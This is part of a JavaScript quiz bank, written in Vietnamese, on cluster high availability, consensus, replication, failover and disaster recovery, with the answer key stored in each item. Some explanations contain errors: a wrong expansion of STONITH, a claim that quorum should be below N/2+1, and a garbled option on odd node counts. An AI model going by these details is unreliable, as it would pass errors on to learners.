      explain: '**Availability** = thời gian service cung cấp / tổng thời gian. Mục tiêu thường là **99.9% (8h downtime/năm)** đến **99.99% (52 phút/năm)**.\n\n| | High Availability | Fault Tolerance |\n|---|---|---|\n| Mục tiêu | Dịch vụ không sập | Không bao giờ mất dữ liệu/sập |\n| Khi node chết | Failover, gián đoạn giây–phút | Chuyển đổi tức thời, không gián đoạn |\n| Đồng bộ | Thường async hoặc sync một phần | Sync hoàn toàn |\n| Chi phí | Trung bình | Rất cao |\n| Ví dụ | 3 web server + LB + replica | Active-active với sync replication, quorum |\n\n**Từ chối chấp nhận (RTO/RPO):**\n\n- **RTO** (Recovery Time Objective): thời gian tối đa chấp nhận để khôi phục\n- **RPO** (Recovery Point Objective): lượng dữ liệu tối đa có thể mất\n\nThiết kế HA đòi hỏi xác định RTO/RPO trước, rồi chọn kiến trúc tương ứng. Không thể "mua" HA bằng cách thêm node mà không nghĩ tới network partition và failover.',
      refs: ['https://en.wikipedia.org/wiki/Fault_tolerance']
    },
    {
      id: 'cluster-03', topic: 'cluster', level: 'advanced',
      question: '**Split-brain** trong cluster là gì và gây hậu quả gì?',
      options: [
        'Các node trong cluster bị chia thành 2 nhóm, mỗi nhóm đều tin mình là chính -> hai leader cùng ghi dữ liệu, gây mất dữ liệu / dữ liệu mâu thuẫn',
        'Một node dùng hết bộ nhớ cluster',
        'Cluster chạy quá nhiều thread',
        'Network bị nghẽn'
      ],
      answer: 0,
      explain: '**Nguyên nhân:** network partition chia cluster thành 2 partition, mỗi partition vẫn đủ số node để tự coi là hợp lệ (ví dụ 5 node, 3-2 split; partition 3 node vẫn đạt quorum 3).\n\n**Hậu quả:** cả 2 leader cùng nhận write -> dữ liệu diverge, hoặc tự động promote master cũ -> mất dữ liệu (khi partition hết, node cũ bị discard).\n\n**Giải pháp:**\n\n1. **Quorum / consensus** (Raft, ZooKeeper, etcd, Paxos) -> chỉ 1 nhóm đạt quorum được quyền leader\n2. **Leader lease / heartbeat timeout** -> node mất liên lạc bị depose\n3. **Fencing** (STONITH: STorage Out-Of-The-Band) -> cô lập node cũ bằng thiết bị quản lý (IPMI, iLO, cloud API)\n4. **Split-brain resolver** ở tầng DB (MySQL Group Replication, Postgres patroni)\n5. **Consistency check** định kỳ (checksum) để phát hiện diverge\n\n```\nNode A (leader) | Partition | Node B (leader)\n     write X            |          write Y\n     --- het partition, hai nhanh lech nhau ---\n```\n\nĐây là lý do **split-brain** là cơn ác mộng vận hành của các hệ thống phân tán.',
      refs: ['https://en.wikipedia.org/wiki/Split-brain_(networking)']
    },
    {
      id: 'cluster-04', topic: 'cluster', level: 'advanced',
      question: '**Consensus algorithm (Raft/Paxos)** giải quyết vấn đề gì?',
      options: [
        'Đảm bảo các node trong hệ phân tán thống nhất về thứ tự các thao tác, kể cả khi có node chết hoặc network partition -> chọn được duy nhất một leader',
        'Tăng tốc độ ghi',
        'Nén dữ liệu',
        'Cân bằng tải'
      ],
      answer: 0,
      explain: '**Consensus** = thỏa thuận về một giá trị/thứ tự chung giữa các node, dù cả một số node hỏng.\n\n**Raft** (dễ hiểu, phổ biến) chia 3 vai trò: **Leader**, **Follower**, **Candidate**. Luôn 1 leader, các follower chỉ nhận log từ leader.\n\n**Cơ chế đồng thuận (majority):** mọi quyết định cần **quorum = floor(N/2)+1** node đồng ý.\n\n**Đặc điểm quan trọng:**\n\n- **Safety** (an toàn): không bao giờ có 2 leader cùng lúc (tránh split-brain)\n- **Availability**: chỉ sập khi mất đa số node -> **N=3 chịu được 1 node chết; N=5 chịu được 2**\n- **Consistency mạnh** cho thao tác ghi qua leader (linearizable)\n\n**Hệ thống dùng consensus:** etcd, ZooKeeper, Consul, TiKV, CockroachDB (multi-Raft), Patroni (PostgreSQL), Elasticsearch (master election).\n\n```yaml\n# etcd - chạy 3 node cho HA\netcd --name etcd-1 \\\n  --initial-cluster \"etcd-1=http://10.0.0.1:2380,etcd-2=http://10.0.0.2:2380,etcd-3=http://10.0.0.3:2380\" \\\n  --initial-advertise-peer-urls http://10.0.0.1:2380 \\\n  --listen-client-urls http://0.0.0.0:2379\n```',
      refs: ['https://raft.github.io/']
    },
    {
      id: 'cluster-05', topic: 'cluster', level: 'advanced',
      question: '**Active-Passive** và **Active-Active** khác nhau thế nào?',
      options: [
        'Active-Passive: chỉ một node active nhận traffic, node còn lại standby (chỉ hoạt động khi có sự cố); Active-Active: tất cả node đều active, chia tải và tự failover lẫn nhau',
        'Active-Passive cho cloud, Active-Active cho on-premise',
        'Active-Passive có nhiều node hơn',
        'Không khác biệt'
      ],
      answer: 0,
      explain: '| | Active-Passive | Active-Active |\n|---|---|---|\n| Active nodes | 1 | Tất cả |\n| Failover | Cần promote (có thể mất vài giây–phút) | Tự động, gần như tức thì |\n| Load | Tập trung 1 node | Chia đều, full utilization |\n| Chi phí | 50% tài nguyên dư thừa | ~100% sử dụng |\n| Data consistency | Đơn giản (1 writer) | Phức tạp, cần conflict resolution |\n| Split-brain risk | Thấp | Cao hơn |\n\n**Ví dụ:**\n\n- Active-Passive: PostgreSQL với Patroni + etcd, MySQL InnoDB Cluster (1 primary, N replica)\n- Active-Active: Cassandra, DynamoDB, Couchbase, TiDB, Kafka (partition leader), Elasticsearch (multi-master đã lỗi thời)\n\n**Active-Active cần giải quyết:**\n\n- **Write conflict** -> Last-write-wins, vector clock, CRDT\n- **Read consistency** -> read-your-writes\n- **Session affinity** -> dùng token hoặc distributed cache\n- **Network partition** -> cần conflict resolution hoặc thiết kế theo CRDT\n\n**Chọn:** Active-Passive đơn giản hơn, phù hợp hệ thống có state phức tạp; Active-Active tận dụng tài nguyên tốt hơn, phù hợp hệ thống partition-tolerant.',
      refs: ['https://en.wikipedia.org/wiki/Active%E2%80%93active_cluster']
    },
    {
      id: 'cluster-06', topic: 'cluster', level: 'advanced',
      question: '**Synchronous vs Asynchronous replication** — khác biệt và khi nào dùng?',
      options: [
        'Sync: replica xác nhận trước khi ghi trả về client (không mất dữ liệu, latency cao); Async: ghi trả về ngay, replica đồng bộ sau (nhanh, có thể mất dữ liệu khi master chết)',
        'Sync cho cloud, async cho on-prem',
        'Async nhanh hơn nhưng không dùng cho database',
        'Không khác biệt'
      ],
      answer: 0,
      explain: '**Synchronous:**\n\n```\nClient --write--> Master --replicate--> Replica --ACK--> Master --ACK--> Client\n```\n\n- **Zero data loss** (RPO = 0)\n- Latency = latency mạng tới replica\n- Nếu replica chết -> write bị block (hoặc fallback async)\n\n**Asynchronous:**\n\n```\nClient --write--> Master --ACK--> Client\n                  |\n                  +--replicate--> Replica (background)\n```\n\n- Nhanh, không chặn\n- **Có thể mất dữ liệu** khi master chết trước khi replica kịp nhận (RPO > 0)\n\n**Hybrid (phổ biến nhất):**\n\n```\nMaster --sync--> Replica-1 (cùng rack, đảm bảo RPO=0)\n       --async--> Replica-2 (khác region, tốc độ)\n```\n\nTham số PostgreSQL:\n\n```\nsynchronous_commit = on            # đồng bộ\nsynchronous_standby_names = \'sync_rep1\'\nsynchronous_commit = remote_apply   # hoặc remote_write\n```\n\n**Quyết định phụ thuộc RPO yêu cầu**: nếu mất 1 phút dữ liệu là không chấp nhận được (ví dụ hệ thống tài chính) -> sync; nếu chấp nhận mất vài giây -> async + backup định kỳ.',
      refs: ['https://www.postgresql.org/docs/current/warm-standby.html']
    },
    {
      id: 'cluster-07', topic: 'cluster', level: 'expert',
      question: 'Vì sao **Heartbeat** và **timeout** là thành phần then chốt của cluster?',
      options: [
        'Các node gửi heartbeat định kỳ để nhau biết còn sống; quá ngưỡng timeout -> node bị coi là chết và bị loại khỏi cluster (failure detection). Timeout quá ngắn -> false positive (nhầm node chết, gây failover không cần thiết); quá dài -> failover chậm',
        'Heartbeat dùng để đồng bộ thời gian',
        'Heartbeat để kiểm tra dung lượng disk',
        'Timeout chỉ liên quan đến HTTP'
      ],
      answer: 0,
      explain: '**Failure detection** dựa trên heartbeat:\n\n```\nNode A  --heartbeat (mỗi 1s)-->  Node B\n         --không nhận trong 5s-->  Node B coi A đã chết\n```\n\n**Trade-off kinh điển:**\n\n```\ntimeout nhỏ (1s):  fail nhanh, nhưng dễ false positive -> dễ failover, mất dữ liệu nếu ghi chưa replicate\ntimeout lớn (30s): fail chậm, downtime dài, nhưng ít false positive\n```\n\n**Bài toán thực tế:** trong cloud, network có thể gián đoạn tạm (GC pause, rolling update, network policy) -> false positive gây **failover storm**.\n\nGiải pháp:\n\n- **Jitter** trong interval (tránh đồng loạt)\n- **Quorum** (cần đa số xác nhận node chết, không chỉ 1)\n- **Fencing** để đảm bảo node cũ không tiếp tục ghi\n- Heartbeat **dedicated** (không dùng chung với data traffic) để tránh nghẽn\n\n```yaml\n# etcd: luu y heartbeat timeout\n--heartbeat-interval=100\n--election-timeout=1000\n```\n\n**Heartbeat vs health check:** health check kiểm tra "dịch vụ có phục vụ được không", heartbeat kiểm tra "node có còn sống và là thành viên hợp lệ không" -> 2 khái niệm khác nhau.',
      refs: ['https://etcd.io/docs/v3.5/op-guide/']
    },
    {
      id: 'cluster-08', topic: 'cluster', level: 'expert',
      question: '**Quorum** trong cluster được tính như thế nào và vì sao số node lẻ là tốt?',
      options: [
        'Quorum = đa số tuyệt đối = floor(N/2)+1; với N=3 cần 2 vote, N=5 cần 3. N lẻ tốn hơn vì mỗi node lẻ thêm 1 vote hiệu quả; N chẵn tốn tài nguyên mà không tăng khả năng chịu lỗi',
        'Quorum = số node tối thiểu chạy được',
        'Quorum = 50% node',
        'Quorum luôn bằng 3'
      ],
      answer: 0,
      explain: '**Công thức:** `quorum = floor(N/2) + 1`\n\n| Số node | Quorum | Chịu được node chết | "Dư" node |\n|---|---|---|---|\n| 1 | 1 | 0 | 0 |\n| 2 | 2 | 0 | 0 (vô dụng!) |\n| 3 | 2 | **1** | 1 |\n| 4 | 3 | **1** | 1 (cùng sức chịu lỗi với N=3) |\n| 5 | 3 | **2** | 2 |\n| 6 | 4 | **2** | 2 (cùng với N=5) |\n| 7 | 4 | **3** | 3 |\n\n**Kết luận:** số node lẻ tối ưu — N=4 không tốt hơn N=3 mà tốn thêm tài nguyên.\n\n**Quan trọng:** quorum nên **nhỏ hơn N/2 + 1** khi cluster có nhiều failure domain. Ví dụ 5 node nhưng 3 node cùng rack:\n\n- Quorum chuẩn = 3 -> chết 1 node trong rack còn 2 -> đạt quorum, OK\n- Nhưng nếu mất cả rack (3 node) -> còn 2 < 3 -> mất quorum\n\n**Giải pháp:** đặt 3 node ở 3 rack/zone khác nhau (cross-rack quorum), hoặc dùng 5-7 node phân bố cân đối.\n\n```yaml\n# ZooKeeper: 3 server, 1 ensemble\nserver.1=zk1:2888:3888\nserver.2=zk2:2888:3888\nserver.3=zk3:2888:3888\n```',
      refs: ['https://en.wikipedia.org/wiki/Quorum_(distributed_computing)']
    },
    {
      id: 'cluster-09', topic: 'cluster', level: 'expert',
      question: '**Blue-Green Deployment** khác **Canary** và **Rolling** như thế nào?',
      options: [
        'Blue-Green: dựng môi trường song song, chuyển traffic đột ngột (cutover) -> rollback nhanh nhưng gián đoạn có thể xảy ra; Canary: phát một phần nhỏ traffic cho bản mới để so sánh; Rolling: thay dần từng instance',
        'Blue-Green chỉ dùng cho database',
        'Canary không có rollback',
        'Rolling cần downtime'
      ],
      answer: 0,
      explain: '**Blue-Green:**\n\n```\n[Blue: v1.0]  <- 100% traffic\n[Green: v1.1] <- 0%   (deploy + test trước)\n--- cutover -->\n[Blue: v1.0]  <- 0%\n[Green: v1.1] <- 100%\n```\n\n- **Rollback**: đổi traffic về lại -> **rất nhanh** (giây)\n- **Nhược**: cần **gấp đôi tài nguyên**, và cutover có thể gây gián đoạn nếu không dùng load balancer có chuyển đổi tức thời\n- **Lưu ý**: database migration phải tương thích ngược (expand-contract) vì có thể rollback\n\n**Canary:**\n\n```\nv1.1 <- 1% traffic (internal users) -> observe 30 phút -> 10% -> 50% -> 100%\n```\n\n- Rủi ro thấp nhất, thu được metric thực tế\n- **Cần**: metric so sánh (error rate, latency p95, business metric)\n- Canary tốn thời gian và cần automation\n\n**Rolling:**\n\n- Ít tài nguyên nhất, không cần downtime\n- Rủi ro: nhiều phiên bản chạy đồng thời -> cần backward compatibility\n\n**Chọn:** hệ thống nhạy cảm -> canary; cần rollback tức thì -> blue-green; tài nguyên hạn chế -> rolling.',
      refs: ['https://martinfowler.com/bliki/BlueGreenDeployment.html']
    },
    {
      id: 'cluster-10', topic: 'cluster', level: 'expert',
      question: 'Quy trình **failover** trong hệ thống có state (ví dụ PostgreSQL với Patroni) diễn ra thế nào?',
      options: [
        'Node leader ngừng heartbeat -> các follower phát hiện qua consensus -> thành viên có log mới nhất được promote thành leader -> client reconnect qua LB/DNS hoặc connection string được cập nhật; cần fencing để tránh 2 leader',
        'LB tự động tạo lại database',
        'Tự động tăng số replica',
        'Không cần can thiệp của operator'
      ],
      answer: 0,
      explain: '```bash\n# Patroni: hien trang thai\npatronictl -c /etc/patroni.yml list\npatronictl -c /etc/patroni.yml history\n\n# Manual failover\npatronictl -c /etc/patroni.yml switchover --leader\npatronictl -c /etc/patroni.yml failover --candidate\n```\n\n**Quy trình chung:**\n\n1. **Detect**: leader ngừng phản hồi heartbeat (quá `TTL`)\n2. **Elect**: các node còn lại tranh chấp quyền leader qua Raft; node có **log mới nhất** thắng (đảm bảo không mất transaction)\n3. **Promote**: replica được promote thành primary, nhận write\n4. **Fencing**: ngăn leader cũ tiếp tục ghi (STONITH qua IPMI/iLO, hoặc cloud API)\n5. **Reconfigure**: client trở lại primary mới\n\n**Rủi ro cần xử lý:**\n\n- **Split-brain**: nếu không fencing, 2 primary cùng nhận write\n- **Connection storm**: toàn bộ client reconnect cùng lúc -> cần connection pooler (PgBouncer) và retry backoff\n- **Data loss**: nếu replication async và chưa kịp đồng bộ\n\n**Vì sao cần manual intervention:** đôi khi failover tự động gây hại lớn hơn lợi ích (ví dụ mất dữ liệu) -> runbook với quyết định của operator là hợp lý với hệ thống quan trọng.',
      refs: ['https://patroni.readthedocs.io/en/latest/']
    },
    {
      id: 'cluster-12', topic: 'cluster', level: 'advanced',
      question: '**Service discovery** giải quyết vấn đề gì trong cluster?',
      options: [
        'Cho phép các service tìm địa chỉ của nhau một cách động, tự cập nhật khi instance thêm/bớt, thay vì hardcode IP trong config',
        'Mã hoá traffic giữa các service',
        'Cân bằng tải',
        'Backup dữ liệu'
      ],
      answer: 0,
      explain: '**Service discovery = registry + discovery client.**\n\n**Cơ chế:**\n\n1. Service đăng ký (register) địa chỉ + metadata vào registry\n2. Heartbeat giữ đăng ký (hoặc TTL tự xoá nếu service chết)\n3. Client tra cứu (lookup) để lấy danh sách instance\n4. Client watch để nhận cập nhật\n\n**Các hệ thống phổ biến:**\n\n| Hệ thống | Ghi chú |\n|---|---|\n| **Consul** | Service registry + health check + KV + DNS |\n| **etcd** | Dùng làm K8s datastore, thường làm registry cho Calico |\n| **ZooKeeper** | Cổ điển, quen thuộc trong doanh nghiệp |\n| **Kubernetes DNS** | Service name -> ClusterIP -> kube-proxy iptables/IPVS |\n| **DNS-SD** (mDNS/Bonjour) | Cho mạng nội bộ, service mesh |\n\n**Trong Kubernetes:**\n\n```yaml\napiVersion: v1\nkind: Service\nmetadata:\n  name: orders-api\nspec:\n  selector:\n    app: orders\n  ports:\n    - port: 80\n      targetPort: 8080\n```\n\n```bash\n# DNS resolve trong pod\nnslookup orders-api.default.svc.cluster.local\n```\n\n**Vấn đề kinh điển của discovery:** **cache stale** -> client vẫn gọi instance đã chết -> lỗi. Giải pháp: TTL ngắn, health check phía client, retry với backoff, và **client-side load balancing** kết hợp.',
      refs: ['https://www.consul.io/docs/discovery/']
    },
    {
      id: 'cluster-14', topic: 'cluster', level: 'expert',
      question: '**Observability** trong cluster là gì và gồm những gì?',
      options: [
        'Thu thập **metrics**, **logs**, **traces** từ toàn hệ thống để hiểu trạng thái và tìm nguyên nhân sự cố; gồm Prometheus + Grafana, ELK/Loki, và Jaeger/OpenTelemetry',
        'Chỉ thu thập log',
        'Chỉ đo CPU',
        'Giám sát uptime của server'
      ],
      answer: 0,
      explain: '**Ba trụ cột của observability:**\n\n| | Metrics | Logs | Traces |\n|---|---|---|---|\n| Dạng | Số liệu tổng hợp theo thời gian | Sự kiện văn bản có cấu trúc | Đường đi của 1 request qua các service |\n| Hỏi | "Có gì bất thường?" | "Chuyện gì đã xảy ra?" | "Request chậm ở đâu?" |\n| Công cụ | Prometheus, Grafana | ELK, Loki, Splunk | Jaeger, Tempo, Datadog APM |\n| Chi phí | Thấp (rẻ) | Cao (nhiều dữ liệu) | Trung bình |\n\n**Stack phổ biến:**\n\n```\nApp --metrics--> Prometheus ---> Grafana (dashboard, alert)\nApp --logs-----> Loki/ELK -----> Grafana (explore)\nApp --traces----> Tempo/Jaeger -> Grafana\nApp <--OTel SDK / Agent----> OTel Collector\n```\n\n**Vì sao cần cho cluster:**\n\n- Phát hiện lỗi sớm (error rate, latency, saturation) trước khi user báo\n- Xác định **node nào** có vấn đề\n- **Distributed tracing** với trace ID xuyên suốt -> tìm bottleneck\n- Cơ sở cho **autoscaling** (HPA dựa trên metric)\n- Post-mortem: có dữ liệu để phân tích sự cố\n\n**Bộ chỉ số chuẩn (USE method / Four Golden Signals):**\n\n- **Latency**: p50, p95, p99 (không chỉ trung bình!)\n- **Traffic**: request/s\n- **Errors**: error rate\n- **Saturation**: CPU, memory, queue depth, connection pool',
      refs: ['https://opentelemetry.io/docs/']
    },
    {
      id: 'cluster-15', topic: 'cluster', level: 'advanced',
      question: '**Multi-AZ** (Availability Zone) khác **Multi-Region** như thế nào?',
      options: [
        'Multi-AZ: nhiều zone trong cùng một region (latency thấp, đồng bộ dữ liệu dễ, chịu lỗi hạ tầng); Multi-Region: nhiều region khác nhau (khắc phục cả thảm họa cấp vùng, latency cao hơn, replication phức tạp)',
        'Multi-AZ cho DB, Multi-Region cho app',
        'Không khác biệt',
        'Multi-Region luôn tốt hơn'
      ],
      answer: 0,
      explain: '**Multi-AZ** (ví dụ AWS AZ a/b/c trong `ap-southeast-1`):\n\n- Latency giữa các AZ: ~1–2ms (network nội bộ)\n- Dữ liệu đồng bộ được (RPO=0 trong RDS Multi-AZ)\n- Chịu lỗi: mất AZ, hỏng rack, sự cố hạ tầng\n- **Không chịu** được: thảm họa cấp region, lỗi người dùng/sai lầm cấu hình, tấn công DDoS phân tán\n\n**Multi-Region:**\n\n- Latency: hàng trăm ms giữa các châu lục -> phải cân nhắc UX (CDN, async)\n- Replication thường **async** -> RPO > 0 (trừ khi dùng sync cross-region, rất tốn kém)\n- Phức tạp: DNS failover, split-brain, quyền truy cập, compliance\n- Chịu được thảm họa cấp region\n\n**Ma trận quyết định:**\n\n```\nNhu cau        | Multi-AZ | Multi-Region\n--------------|----------|------------\nHA             |  Co      |  Co\nZero data loss |  Co      |  Kho (chi phi dat)\nChi phi        |  Thap    |  Cao\nDo phuc tap   |  Thap    |  Cao\n```\n\n**Thực tế:** hầu hết hệ thống nên dùng **Multi-AZ làm mặc định**, thêm Multi-Region chỉ khi business yêu cầu (compliance, uptime cam kết, phục vụ khách toàn cầu với latency thấp).',
      refs: ['https://aws.amazon.com/about-aws/global-infrastructure/']
    },
    {
      id: 'cluster-17', topic: 'cluster', level: 'expert',
      question: '**Chaos Engineering** (kiểm thử hệ thống bằng cách chủ động gây lỗi) được áp dụng thế nào?',
      options: [
        'Chủ động gây lỗi trong môi trường production (kill pod, tăng latency, mất mạng) để kiểm chứng hệ thống failover đúng như thiết kế -> phát hiện lỗi trước khi xảy ra thật',
        'Dùng để phá hệ thống khi gặp sự cố',
        'Kiểm thử hiệu năng với nhiều request',
        'Chỉ áp dụng cho database'
      ],
      answer: 0,
      explain: '**Nguyên tắc của Netflix Chaos Monkey:** "nếu thứ gì đó có thể hỏng, nó *sẽ* hỏng — hãy hỏng nó trong điều kiện kiểm soát".\n\n**Các công cụ:** Chaos Monkey (Netflix), LitmusChaos, Chaos Mesh, Gremlin, Toxiproxy (network), Polly.\n\n**Quy trình:**\n\n1. **Hypothesis**: "Khi node DB chết, hệ thống failover trong 30s và không mất dữ liệu"\n2. **Steady state**: xác định metric bình thường\n3. **Inject**: gây lỗi\n4. **Observe**: so sánh với hypothesis\n5. **Learn**: sửa, rồi mở rộng phạm vi\n\n```yaml\n# LitmusChaos - pod chaos\napiVersion: litmuschaos.io/v1beta1\nkind: PodChaos\nmetadata:\n  name: pod-delete-chaos\nspec:\n  mode: one\n  selector:\n    matchLabels: { app: orders-api }\n  chaosActions:\n    - action: pod-delete\n      duration: \"30s\"\n```\n\n**Nguyên tắc an toàn:**\n\n- Chỉ chạy ở **production đã có traffic thật** (nếu chạy ở staging, hệ thống chưa chịu tải thật -> kết quả không đáng tin)\n- Bắt đầu với **blast radius nhỏ** (1 pod, 1 node, giờ thấp điểm)\n- Có **abort criteria** và **rollback** tự động\n- Luôn có người canh giám\n- Kết hợp với **GameDay** (diễn tập sự cố cho cả team, cả khách hàng)',
      refs: ['https://principlesofchaos.org/']
    },
    {
      id: 'cluster-18', topic: 'cluster', level: 'expert',
      question: 'Khi thiết kế **disaster recovery** cho hệ thống có state, cần lưu ý điều gì?',
      options: [
        'Xác định RTO/RPO trước; replication chỉ bảo vệ khỏi mất node, **không** bảo vệ khỏi xoá nhầm, bug dữ liệu, ransomware -> cần **backup** định kỳ, lưu **offsite/immutable** (WORM), và **test restore** thường xuyên',
        'Backup mỗi ngày là đủ',
        'Replication đủ để bảo vệ mọi rủi ro',
        'Chỉ cần RAID'
      ],
      answer: 0,
      explain: '**Phân loại rủi ro và công cụ tương ứng:**\n\n| Rủi ro | Replication có đủ? | Cần thêm |\n|---|---|---|\n| Node/host chết | Đủ | — |\n| Mất AZ/region | Cần multi-region | Backup offsite |\n| Xoá nhầm / bug | **Không** | Backup + PITR |\n| Ransomware / mã hoá | **Không** | Backup immutable (WORM/offline) |\n| Sai lầm người | **Không** | Quy trình duyệt, audit log |\n\n**Chiến lược backup (3-2-1):**\n\n- **3** bản sao dữ liệu\n- **2** media khác nhau (disk + object storage/tape)\n- **1** bản ngoài site\n\n```bash\n# PostgreSQL: backup + WAL archiving (PITR)\npg_basebackup -D /backup/base -Ft -z -P\n# restore denh mot moc thoi gian bat ky\nrestore_command = \'cp /backup/wal/%f %p\'\nrecovery_target_time = \'2026-01-15 10:30:00\'\n```\n\n**Điểm mấu chốt: backup chưa được test = không có backup.** Phải có quy trình **restore drill** định kỳ (quarterly) với đo thời gian thực tế để xác nhận RTO đạt được.',
      refs: ['https://www.postgresql.org/docs/current/continuous-archiving.html']
    },
    {
      id: 'cluster-20', topic: 'cluster', level: 'advanced',
      question: '**Distributed lock** khác **mutex** thông thường ở điểm nào và cần lưu ý gì?',
      options: [
        'Mutex chỉ dùng trong 1 process; distributed lock phải xử lý network failure, clock skew và node crash -> cần đảm bảo **mutual exclusion**, **deadlock-free**, và **lease có TTL**. Thuật toán phổ biến: Redlock hay thiết kế dựa trên consensus',
        'Không có khác biệt',
        'Distributed lock nhanh hơn',
        'Mutex bảo mật hơn'
      ],
      answer: 0,
      explain: '**Thách thức của distributed lock:**\n\n1. **Node giữ lock chết** -> lock không được giải phóng -> cần **TTL/lease**\n2. **Clock skew** -> so sánh thời gian không chính xác -> dùng **Lamport clock** hoặc server-side TTL\n3. **Network partition** -> 2 node cùng nghĩ mình giữ lock -> **split-brain**\n4. **Slow GC pause** -> node vẫn "sống" nhưng không phản hồi -> lease hết hạn trong lúc nó còn giữ tài nguyên\n\n**Cách tiếp cận:**\n\n- **Lease-based** (Redis, etcd): `SET key val NX PX ttl`, heartbeat renew\n\n```bash\nSET lock:invoice:42 \"$HOSTNAME\" NX PX 30000\n```\n\n- **Consensus-based** (etcd/ZooKeeper): tạo **ephemeral sequential node**; chỉ node có znode nhỏ nhất mới giữ lock\n- **Redlock**: thuật toán của Redis, thu thập lock từ N node độc lập với đa số -> giảm ảnh hưởng clock skew. Lưu ý: **Martin Kleppmann** đã chỉ ra ra các phê phán về tính đúng đắn của Redlock trong môi trường thực tế\n\n**Khuyến nghị thực tế:** tránh distributed lock nếu có thể. Nhiều trường hợp dùng **idempotency key**, **unique constraint** trong DB, hoặc **outbox pattern** là an toàn hơn và đơn giản hơn.\n\n```sql\n-- Idempotency: unique constraint thay cho distributed lock\nCREATE UNIQUE INDEX idx_idem ON payments(idempotency_key);\n```',
      refs: ['https://martin.kleppmann.com/2016/02/08/how-to-do-distributed-locking.html']
    }
  ];

  // Validate data integrity at load time (dev aid).
  (function validate() {
    var seen = Object.create(null);
    for (var i = 0; i < QUESTIONS.length; i++) {
      var q = QUESTIONS[i];
      if (seen[q.id]) { console.warn('[quiz] Duplicate question id: ' + q.id); }
      seen[q.id] = true;
      if (!TOPICS[q.topic]) { console.warn('[quiz] Unknown topic in ' + q.id + ': ' + q.topic); }
      if (!Array.isArray(q.options) || q.options.length < 2) { console.warn('[quiz] Bad options in ' + q.id); }
      if (typeof q.answer !== 'number' || q.answer < 0 || q.answer >= q.options.length) {
        console.warn('[quiz] Bad answer index in ' + q.id);
      }
    }
  })();

  global.QUESTION_BANK = {
    topics: TOPICS,
    questions: QUESTIONS
  };
})(window);
